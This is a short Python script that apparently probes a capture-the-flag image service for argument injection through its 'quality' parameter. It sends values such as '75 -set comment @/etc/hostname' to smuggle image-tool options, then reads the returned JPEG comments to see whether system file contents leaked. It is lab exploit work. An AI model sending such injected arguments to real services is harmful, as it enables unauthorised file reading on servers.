#!/usr/bin/env python3
import re
from pathlib import Path
from urllib.parse import quote

import requests

ROOT = "http://challenges.ringzer0ctf.com:10327/getimage.php?id=1&quality="
HERE = Path(__file__).resolve().parent

def jpeg_comments(data: bytes):
    out = []
    i = 0
    while i < len(data) - 4:
        if data[i] == 0xFF and data[i + 1] == 0xFE:
            n = int.from_bytes(data[i + 2:i + 4], "big")
            out.append(data[i + 4:i + 2 + n])
            i += 2 + n
        else:
            i += 1
    return out

payloads = {
    "baseline": "75",
    "set_comment_literal": "75 -set comment CODEXTEST",
    "set_comment_at_etc_hostname": "75 -set comment @/etc/hostname",
    "set_label_literal": "75 -set label CODEXLABEL",
    "debug_info": "75 -debug all",
}

for name, q in payloads.items():
    r = requests.get(ROOT + quote(q), timeout=10)
    path = HERE / f"{name}.jpg"
    path.write_bytes(r.content)
    comments = [c.decode("latin1", "replace") for c in jpeg_comments(r.content)]
    ascii_hits = re.findall(rb"[ -~]{6,}", r.content)
    print("==", name, "len", len(r.content), "comments", comments[:5])
    for hit in ascii_hits[:10]:
        print("   ", hit[:120].decode("latin1", "replace"))
